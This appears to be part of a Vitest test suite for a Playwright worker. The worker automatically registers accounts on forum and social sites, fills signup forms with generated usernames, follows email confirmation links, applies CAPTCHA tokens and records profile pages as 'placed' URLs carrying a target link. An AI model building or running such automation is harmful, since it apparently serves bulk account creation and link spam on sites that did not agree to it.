    const editControls = { evaluateAll: vi.fn(async () => [0]), nth: vi.fn(() => editControl) };
    const hiddenField = { isVisible: vi.fn(async () => false) };
    const fields = { count: vi.fn(async () => 1), nth: vi.fn(() => hiddenField) };
    const page = {
      url: () => "https://site.example/user/verified-user/",
      evaluate: vi.fn().mockResolvedValueOnce(true).mockResolvedValueOnce(false),
      locator: vi.fn((selector: string) => selector.startsWith("a.js-openclose") ? editControls : fields),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const dleJob = { ...job, registrationIdentity: { username: "verified-user" } } satisfies WorkerJobPayload;

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "openDleProfileEdit", timeoutMs: 1_000 },
      dleJob,
      { authenticatedSession: true }
    )).rejects.toThrow("DLE owner profile edit panel did not open");
    expect(editControl.click).toHaveBeenCalledOnce();
  });

  it("recognizes only an exact same-site WoWonder unusual-login challenge", () => {
    expect(isExactWoWonderUnusualLoginUrl("https://social.example/unusual-login", "social.example")).toBe(true);
    expect(isExactWoWonderUnusualLoginUrl("https://social.example/unusual-login/", "social.example")).toBe(true);
    expect(isExactWoWonderUnusualLoginUrl("https://social.example/unusual-login-help", "social.example")).toBe(false);
    expect(isExactWoWonderUnusualLoginUrl("https://external.example/unusual-login", "social.example")).toBe(false);
    expect(isExpectedWoWonderUnusualLoginText(
      "Confirm Your Account. We have sent you an email with the confirmation code."
    )).toBe(true);
    expect(isExpectedWoWonderUnusualLoginText("Confirm your password to continue")).toBe(false);
  });

  it("accepts only same-site WoWonder password reset routes", () => {
    expect(isExactWoWonderPasswordResetUrl("https://site.example/reset-password/abc", "site.example")).toBe(true);
    expect(isExactWoWonderPasswordResetUrl("https://site.example/index.php?link1=reset-password&code=abc", "site.example")).toBe(true);
    expect(isExactWoWonderPasswordResetUrl("https://site.example/welcome", "site.example")).toBe(false);
    expect(isExactWoWonderPasswordResetUrl("https://external.example/reset-password/abc", "site.example")).toBe(false);
  });

  it("selects one visible internal login route even when the link is localized", () => {
    expect(selectSafeLoginNavigationIndexes([
      { index: 0, visible: true, href: "https://site.example/search", text: "検索" },
      { index: 1, visible: true, href: "https://site.example/account/login", text: "ログイン" },
      { index: 2, visible: true, href: "https://site.example/register", text: "Create account" },
      { index: 3, visible: true, href: "https://external.example/login", text: "Log in" }
    ], "site.example")).toEqual([1]);
  });

  it("accepts an exact Login here label when the observed login page is the site root", () => {
    expect(selectSafeLoginNavigationIndexes([
      { index: 0, visible: true, href: "https://site.example", text: "Login here!" },
      { index: 1, visible: true, href: "https://site.example/register", text: "Register" }
    ], "site.example")).toEqual([0]);
  });

  it("ignores social OAuth routes when an exact assigned-credential login link exists", () => {
    expect(selectSafeLoginNavigationIndexes([
      { index: 0, visible: true, href: "https://site.example/auth/facebook", text: "Continue with Facebook" },
      { index: 1, visible: true, href: "https://site.example/login", text: "Log In" }
    ], "site.example")).toEqual([1]);
  });

  it("refuses ambiguous or non-login account routes", () => {
    expect(selectSafeLoginNavigationIndexes([
      { index: 0, visible: true, href: "https://site.example/login", text: "Log in" },
      { index: 1, visible: true, href: "https://site.example/sign-in", text: "Sign in" }
    ], "site.example")).toEqual([0, 1]);
    expect(selectSafeLoginNavigationIndexes([
      { index: 0, visible: true, href: "https://site.example/account", text: "My account" },
      { index: 1, visible: true, href: "https://site.example/logout", text: "Log out" }
    ], "site.example")).toEqual([]);
  });

  it("accepts duplicate visible Login controls only when they share one exact destination", () => {
    expect(selectSingleSafeLoginNavigationIndex([
      { index: 2, visible: true, href: "https://site.example/", text: "Login" },
      { index: 8, visible: true, href: "https://site.example/", text: "Login" }
    ], "site.example")).toBe(2);
    expect(selectSingleSafeLoginNavigationIndex([
      { index: 2, visible: true, href: "https://site.example/", text: "Login" },
      { index: 8, visible: true, href: "https://site.example/account/login", text: "Login" }
    ], "site.example")).toBeNull();
  });

  it("stops a post-registration redirect before inspecting an external provider", async () => {
    let currentUrl = "https://site.example/logmein?account_type=WPCC";
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async () => {
        currentUrl = "https://wordpress.com/log-in/?redirect_to=https%3A%2F%2Fsite.example";
      })
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "goto", url: "https://site.example/logmein?account_type=WPCC" },
        job,
        { registrationCompleted: true, registrationCheckpointUrl: "https://site.example/registered" }
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "external_post_registration_redirect",
        currentUrl: "https://wordpress.com/log-in/?redirect_to=https%3A%2F%2Fsite.example"
      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("stops an external redirect after ordinary scenario navigation", async () => {
    let currentUrl = "https://site.example/start";
    const page = {
      url: () => currentUrl,
      goto: vi.fn(async () => {
        currentUrl = "https://accounts.external.example/login";
      })
    };

    await expect(
      runPlaywrightStep(page as never, "/tmp", { action: "goto", url: "{{siteUrl}}/start" }, job, {})
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "external_scenario_redirect",
        currentUrl: "https://accounts.external.example/login",
        expectedSiteDomain: "site.example",
        phase: "after_goto"
      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("stops before a runtime-template fill on an external page", async () => {
    const locator = vi.fn();
    const page = {
      url: () => "https://external.example/credential-form",
      locator
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "fill", selector: "input[type='email']", value: "{{email}}" },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "manual_review",
      retryable: false,
      context: expect.objectContaining({
        manualReviewCode: "external_scenario_redirect",
        phase: "before_fill"
      })
    } satisfies Partial<PlaywrightStepError>);
    expect(locator).not.toHaveBeenCalled();
  });

  it("asserts page content through DOM text, form values and attributes", async () => {
    const page = {
      evaluate: vi.fn(async () => true)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "assertPageContains", value: "{{plainUrl}}" }, job, {});

    expect(page.evaluate).toHaveBeenCalledWith(expect.any(Function), "https://target.example/page?x=1 2");
  });

  it("fails page content assertions when the expected value is absent", async () => {
    const page = {
      evaluate: vi.fn(async () => false)
    };

    await expect(runPlaywrightStep(page as never, "/tmp", { action: "assertPageContains", value: "{{plainUrl}}" }, job, {})).rejects.toThrow(
      "Expected page content to contain https://target.example/page?x=1 2"
    );
  });

  it("asserts attributes on attached hidden controls without requiring visibility", async () => {
    const locator = {
      waitFor: vi.fn(async () => undefined),
      getAttribute: vi.fn(async () => "hidden")
    };
    const page = { locator: vi.fn(() => locator) };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "assertAttachedAttributeContains",
        selector: "input[name='creation_time'][type='hidden']",
        attribute: "type",
        value: "hidden"
      },
      job,
      {}
    );

    expect(locator.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 15_000 });
    expect(locator.getAttribute).toHaveBeenCalledWith("type");
  });

  it("fails an attached hidden-control assertion when the attribute is wrong", async () => {
    const locator = {
      waitFor: vi.fn(async () => undefined),
      getAttribute: vi.fn(async () => "text")
    };
    const page = { locator: vi.fn(() => locator) };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "assertAttachedAttributeContains",
        selector: "input[name='creation_time'][type='hidden']",
        attribute: "type",
        value: "hidden"
      },
      job,
      {}
    )).rejects.toThrow("attribute type to contain hidden");
    expect(locator.waitFor).toHaveBeenCalledWith({ state: "attached", timeout: 15_000 });
  });

  it("resolves a phpBB2 public profile through the authenticated request context", async () => {
    let currentUrl = "https://directory-fixture-b.example/phpBB2/profile.php";
    const requestGet = vi.fn(async () => ({
      ok: () => true,
      status: () => 200,
      text: async () => `
        <a href="profile.php?mode=viewprofile&amp;u=793252&amp;sid=volatile">other-user</a>
        <a href="profile.php?mode=viewprofile&amp;u=793251&amp;sid=volatile">calebmorgan3h4ab9fi</a>
      `
    }));
    const page = {
      url: () => currentUrl,
      context: () => ({ request: { get: requestGet } }),
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      })
    };
    const state: PlaywrightStepState = {};
    const phpBbJob = {
      ...job,
      site: { ...job.site, domain: "directory-fixture-b.example", url: "https://directory-fixture-b.example/phpBB2/" },
      registrationIdentity: { username: "calebmorgan3h4ab9fi" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "openPhpBb2PublicProfileByUsername",
        settingsUrl: "https://directory-fixture-b.example/phpBB2/profile.php?mode=editprofile",
        timeoutMs: 20_000
      },
      phpBbJob,
      state
    );

    expect(requestGet).toHaveBeenCalledWith(
      "https://directory-fixture-b.example/phpBB2/memberlist.php?mode=joined&order=DESC",
      expect.objectContaining({ failOnStatusCode: false })
    );
    expect(page.goto).toHaveBeenCalledWith(
      "https://directory-fixture-b.example/phpBB2/profile.php?mode=viewprofile&u=793251",
      expect.any(Object)
    );
    expect(state).toMatchObject({
      profileUrl: "https://directory-fixture-b.example/phpBB2/profile.php?mode=viewprofile&u=793251",
      placedUrl: "https://directory-fixture-b.example/phpBB2/profile.php?mode=viewprofile&u=793251"
    });
  });

  it("throws typed non-retryable errors for explicit manual review steps", async () => {
    await expect(
      runPlaywrightStep({} as never, "/tmp", { action: "manualReview", message: "Needs operator check for {{siteDomain}}" }, job, {})
    ).rejects.toMatchObject({
      message: "Needs operator check for site.example",
      errorType: "manual_review",
      retryable: false,
      context: { manualReviewReason: "Needs operator check for site.example" }
    } satisfies Partial<PlaywrightStepError>);
  });

  it("rejects an arbitrary registration redirect without account or authentication evidence", async () => {
    const state: PlaywrightStepState = {};
    const page = {
      url: vi.fn(() => "https://site.example/go/api?action=login"),
      evaluate: vi.fn(async () => ({ registrationClosed: false, emailConfirmationRequired: false, validationMessages: [] })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        state
      )
	    ).rejects.toMatchObject({
	      errorType: "validation",
	      retryable: false,
	      context: expect.objectContaining({
	        manualReviewCode: "registration_ambiguous",
	        currentUrl: "https://site.example/go/api?action=login",
	        registrationOutcome: expect.objectContaining({ outcome: "ambiguous" })
	      })
	    } satisfies Partial<PlaywrightStepError>);
    expect(state.registrationCompleted).not.toBe(true);
  });

  it("classifies rejected registration forms before profile discovery starts", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/register#signup.form",
        validationMessages: ["Email already exists for person@example.com"]
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        {}
      )
	    ).rejects.toMatchObject({
	      message: "Registration returned duplicate account errors",
	      errorType: "validation",
	      retryable: false,
	      context: expect.objectContaining({
	        manualReviewCode: "registration_duplicate_account",
	        validationMessages: ["Email already exists for [email]"],
	        registrationOutcome: expect.objectContaining({ outcome: "duplicate_account" })
	      })
	    } satisfies Partial<PlaywrightStepError>);
  });

  it("accepts an explicit account-created signal even when the landing page keeps its signup form", async () => {
    const state: PlaywrightStepState = {};
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/register#signup.form",
        accountCreatedSignal: "account has been validated",
        captchaSelector: "iframe[src*='recaptcha']",
        validationMessages: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
      job,
      state
    );

    expect(state.registrationCompleted).toBe(true);
    expect(page.evaluate).toHaveBeenCalledTimes(1);
  });

  it("accepts a confirmed authenticated session even when the landing page keeps its signup form", async () => {
    const state: PlaywrightStepState = {};
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/register#signup.form",
        authenticatedSignal: "sign out /logout",
        validationMessages: [],
        invalidFields: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      {
        action: "registrationCheckpoint",
        registrationUrl: "https://site.example/register",
        timeoutMs: 1000,
        allowRegistrationRepair: false
      },
      job,
      state
    );

    expect(state).toMatchObject({
      authenticatedSession: true,
      registrationCompleted: true,
      registrationCheckpointUrl: "https://site.example/register"
    });
    expect(page.evaluate).toHaveBeenCalledTimes(1);
  });

  it("does not let an authenticated-session signal override registration validation errors", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/register#signup.form",
        authenticatedSignal: "sign out /logout",
        validationMessages: ["Email already exists for person@example.com"],
        invalidFields: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        {
          action: "registrationCheckpoint",
          registrationUrl: "https://site.example/register",
          timeoutMs: 1000,
          allowRegistrationRepair: false
        },
        job,
        {}
      )
	    ).rejects.toMatchObject({
	      errorType: "validation",
	      context: expect.objectContaining({
	        manualReviewCode: "registration_duplicate_account",
	        validationMessages: ["Email already exists for [email]"],
	        registrationOutcome: expect.objectContaining({ outcome: "duplicate_account" })
	      })
	    } satisfies Partial<PlaywrightStepError>);
  });

  it("repairs one incomplete registration form and confirms the submitted account", async () => {
    const state: PlaywrightStepState = {};
    const emptyLocator = {
      waitFor: vi.fn(async () => undefined),
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      url: vi.fn(() => "https://site.example/dashboard"),
      evaluate: vi
        .fn()
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          registrationForm: "/register#signup.form",
          validationMessages: ["Username is required"]
        })
        .mockResolvedValueOnce(false)
        .mockResolvedValueOnce({
          attempted: true,
          changed: true,
          submitted: true,
          filledFields: ["username"],
          selectedFields: [],
          checkedFields: [],
          blockedFields: []
        })
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          authenticatedSignal: "logout /logout",
          validationMessages: []
        }),
      locator: vi.fn(() => emptyLocator),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 2000 },
      emailJob,
      state
    );

    expect(state).toMatchObject({
      registrationCompleted: true,
      registrationUrl: "https://site.example/register",
      registrationCheckpointUrl: "https://site.example/dashboard",
      assignedUsername: expect.any(String)
    });
    expect(page.evaluate).toHaveBeenCalledTimes(5);
  });

  it("skips bounded optional photo and contact-import steps after completing required signup fields", async () => {
    const state: PlaywrightStepState = {};
    const emptyLocator = {
      waitFor: vi.fn(async () => undefined),
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      url: vi.fn(() => "https://site.example/dashboard"),
      evaluate: vi
        .fn()
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          registrationForm: "/signup#profile.global-form",
          validationMessages: []
        })
        .mockResolvedValueOnce(false)
        .mockResolvedValueOnce({
          attempted: true,
          changed: true,
          submitted: true,
          filledFields: ["last name"],
          selectedFields: ["birth year"],
          checkedFields: [],
          blockedFields: []
        })
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          registrationForm: "/signup#photo.global-form",
          validationMessages: []
        })
        .mockResolvedValueOnce(true)
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          registrationForm: "/signup#invite.global-form",
          validationMessages: []
        })
        .mockResolvedValueOnce(true)
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          authenticatedSignal: "logout /logout",
          validationMessages: []
        }),
      locator: vi.fn(() => emptyLocator),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 2000 },
      emailJob,
      state
    );

    expect(state.registrationCompleted).toBe(true);
    expect(page.evaluate).toHaveBeenCalledTimes(8);
  });

  it("records a blocked phone field without resubmitting the registration form", async () => {
    const emptyLocator = {
      waitFor: vi.fn(async () => undefined),
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi
        .fn()
        .mockResolvedValueOnce({
          registrationClosed: false,
          emailConfirmationRequired: false,
          registrationForm: "/register#signup.form",
          validationMessages: ["Phone is required"]
        })
        .mockResolvedValueOnce(false)
        .mockResolvedValueOnce({
          attempted: true,
          changed: false,
          submitted: false,
          filledFields: [],
          selectedFields: [],
          checkedFields: [],
          blockedFields: ["phone required"]
        }),
      locator: vi.fn(() => emptyLocator),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 2000 },
        emailJob,
        {}
      )
	    ).rejects.toMatchObject({
	      errorType: "validation",
	      retryable: false,
	      context: expect.objectContaining({
	        manualReviewCode: "registration_form_rejected",
	        registrationOutcome: expect.objectContaining({ outcome: "still_on_registration_with_errors" }),
	        registrationRepair: expect.objectContaining({
	          submitted: false,
	          blockedFields: ["phone required"]
        })
      })
    } satisfies Partial<PlaywrightStepError>);
    expect(page.evaluate).toHaveBeenCalledTimes(3);
  });

  it("never runs the generic registration repair when an exact one-shot adapter disables it", async () => {
    const emptyLocator = {
      waitFor: vi.fn(async () => undefined),
      count: vi.fn(async () => 0),
      nth: vi.fn()
    };
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/register#signup.form",
        validationMessages: [],
        invalidFields: []
      })),
      locator: vi.fn(() => emptyLocator),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        {
          action: "registrationCheckpoint",
          registrationUrl: "https://site.example/register",
          timeoutMs: 2_000,
          allowRegistrationRepair: false
        },
        emailJob,
        {}
      )
	    ).rejects.toMatchObject({
	      errorType: "validation",
	      context: expect.objectContaining({
	        manualReviewCode: "registration_ambiguous",
	        registrationOutcome: expect.objectContaining({ outcome: "ambiguous" })
	      })
	    } satisfies Partial<PlaywrightStepError>);
    expect(page.evaluate).toHaveBeenCalledTimes(1);
  });

  it("defers CAPTCHA encountered at the registration checkpoint", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        captchaSelector: ".cf-turnstile",
        registrationForm: "/register#signup.form",
        validationMessages: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "captcha",
      retryable: false,
	      context: expect.objectContaining({
	        manualReviewCode: "registration_captcha_deferred",
	        captchaSelector: ".cf-turnstile",
	        registrationOutcome: expect.objectContaining({ outcome: "captcha_failed" })
	      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("distinguishes a rejected provider token from a CAPTCHA that was never solved", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        captchaSelector: ".g-recaptcha",
        registrationForm: "/register#signup.form",
        validationMessages: [],
        invalidFields: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1_000 },
      job,
      { captchaSolvedAt: Date.now() }
    )).rejects.toMatchObject({
	      context: expect.objectContaining({
	        manualReviewCode: "registration_captcha_deferred",
	        captchaSolved: true,
	        manualReviewReason: expect.stringContaining("CAPTCHA token was applied"),
	        registrationOutcome: expect.objectContaining({ outcome: "captcha_failed" })
	      })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("does not treat an empty registration page as a successful account", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({ registrationClosed: false, emailConfirmationRequired: false, validationMessages: [] })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        {}
      )
	    ).rejects.toMatchObject({
	      errorType: "validation",
	      retryable: false,
	      context: expect.objectContaining({
	        manualReviewCode: "registration_ambiguous",
	        registrationOutcome: expect.objectContaining({ outcome: "ambiguous" })
	      })
	    } satisfies Partial<PlaywrightStepError>);
  });

  it("keeps an empty checkpoint pending until the mandatory fresh-login proof runs", async () => {
    const state = { freshLoginVerificationPending: true };
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({ registrationClosed: false, emailConfirmationRequired: false, validationMessages: [] })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        state
      )
    ).resolves.toBeUndefined();

    expect(state).not.toHaveProperty("registrationCompleted", true);
    expect(state).toMatchObject({ registrationCheckpointUrl: "https://site.example/register" });
  });

  it("classifies a registration-side database crash as a terminal site error", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        serverErrorSignal: "uncaught mysqli_sql_exception",
        validationMessages: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "validation",
      retryable: false,
      context: expect.objectContaining({ manualReviewCode: "registration_site_server_error" })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("accepts a visible assigned username as an authenticated same-page signup result", async () => {
    const state: PlaywrightStepState = { assignedUsername: "clararegymn25x2" };
    const page = {
      url: vi.fn(() => "https://site.example/register"),
      evaluate: vi
        .fn()
        .mockResolvedValueOnce({ registrationClosed: false, emailConfirmationRequired: false, validationMessages: [] })
        .mockResolvedValueOnce(true),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
      job,
      state
    );

    expect(state).toMatchObject({
      registrationCompleted: true,
      registrationCheckpointUrl: "https://site.example/register"
    });
    expect(page.evaluate).toHaveBeenCalledTimes(2);
  });

  it("treats a mixed form on an explicit login URL as login instead of registration", async () => {
    const page = {
      url: vi.fn(() => "https://site.example/login/"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/login/#mixed.form",
        validationMessages: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await expect(
      runPlaywrightStep(
        page as never,
        "/tmp",
        { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
        job,
        {}
      )
    ).rejects.toMatchObject({
      errorType: "auth",
      context: expect.objectContaining({ manualReviewCode: "registration_login_required" })
    } satisfies Partial<PlaywrightStepError>);
  });

  it("does not mistake an authenticated registration-abort form for the signup form", async () => {
    const state: PlaywrightStepState = {};
    const page = {
      url: vi.fn(() => "https://site.example/register/complete?registered=true"),
      evaluate: vi.fn(async () => ({
        registrationClosed: false,
        emailConfirmationRequired: false,
        registrationForm: "/register/abort#-.-",
        validationMessages: []
      })),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 1000 },
      job,
      state
    );

    expect(state).toMatchObject({
      registrationCompleted: true,
      registrationCheckpointUrl: "https://site.example/register/complete?registered=true"
    });
  });

  it("opens a matching confirmation email when the checkpoint detects email verification", async () => {
    let currentUrl = "https://site.example/register/complete";
    const state: PlaywrightStepState = {};
    const page = {
      url: vi.fn(() => currentUrl),
      evaluate: vi
        .fn()
        .mockResolvedValueOnce({ registrationClosed: false, emailConfirmationRequired: true, validationMessages: [] })
        .mockResolvedValueOnce({ registrationClosed: false, emailConfirmationRequired: false, accountCreatedSignal: "account created", validationMessages: [] }),
      goto: vi.fn(async (url: string) => {
        currentUrl = url;
      }),
      locator: vi.fn(() => ({ waitFor: vi.fn(async () => undefined) })),
      waitForTimeout: vi.fn(async () => undefined)
    };
    const emailJob = {
      ...job,
      email: { id: "email-1", email: "profile-test@example.com", password: "test-password" }
    } satisfies WorkerJobPayload;

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "registrationCheckpoint", registrationUrl: "https://site.example/register", timeoutMs: 2000 },
      emailJob,
      state
    );

    expect(waitForMagicLink).toHaveBeenCalledWith(expect.objectContaining({ urlContains: "site.example" }));
    expect(page.goto).toHaveBeenCalledWith("https://site.example/confirm?token=abc", expect.objectContaining({ waitUntil: "domcontentloaded" }));
    expect(state).toMatchObject({
      emailLink: "https://site.example/confirm?token=abc",
      registrationCompleted: true,
      registrationCheckpointUrl: "https://site.example/confirm?token=abc"
    });
  });

  it("caps generic generated usernames at 15 characters", async () => {
    const username = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn(async () => 15),
      fill: vi.fn()
    };
    const collection = {
      count: vi.fn(async () => 1),
      nth: vi.fn(() => username)
    };
    const emptyForms = { count: vi.fn(async () => 0) };
    const page = {
      locator: vi.fn((selector: string) => (selector === "form" ? emptyForms : collection)),
      waitForTimeout: vi.fn(async () => undefined)
    };

    const state: PlaywrightStepState = { profileName: "Clara Reed", profileSlug: "clara-reed" };
    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fillIfVisible", selector: "input[name='username']", value: "{{uniqueUsername}}" },
      { ...job, id: "job-r6xji3l" },
      state
    );

    expect(String(username.fill.mock.calls[0]?.[0])).toHaveLength(15);
    expect(state.assignedUsername).toBe(username.fill.mock.calls[0]?.[0]);
  });

  it("fills the first visible locator when selectors match hidden duplicates", async () => {
    const filled: string[] = [];
    const hidden = {
      isVisible: vi.fn(async () => false),
      fill: vi.fn()
    };
    const visible = {
      isVisible: vi.fn(async () => true),
      fill: vi.fn(async (value: string) => {
        filled.push(value);
      })
    };
    const collection = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? hidden : visible))
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(page as never, "/tmp", { action: "fill", selector: "input[name='password']", value: "{{sitePassword}}" }, job, {});

    expect(hidden.fill).not.toHaveBeenCalled();
    expect(visible.fill).toHaveBeenCalledWith("site-test-password-Aa1!");
    expect(filled).toEqual(["site-test-password-Aa1!"]);
  });

  it("skips visible checkbox fields when filling broad username selectors", async () => {
    const checkbox = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn(async () => false),
      fill: vi.fn()
    };
    const username = {
      isVisible: vi.fn(async () => true),
      evaluate: vi.fn(async () => true),
      fill: vi.fn()
    };
    const collection = {
      count: vi.fn(async () => 2),
      nth: vi.fn((index: number) => (index === 0 ? checkbox : username))
    };
    const page = {
      locator: vi.fn(() => collection),
      waitForTimeout: vi.fn(async () => undefined)
    };

    await runPlaywrightStep(
      page as never,
      "/tmp",
      { action: "fill", selector: "input[name*='user' i], input[id*='user' i], input[name*='name' i]", value: "maya-bennett" },
      job,
      {}
    );

    expect(checkbox.fill).not.toHaveBeenCalled();
    expect(username.fill).toHaveBeenCalledWith("maya-bennett");
  });

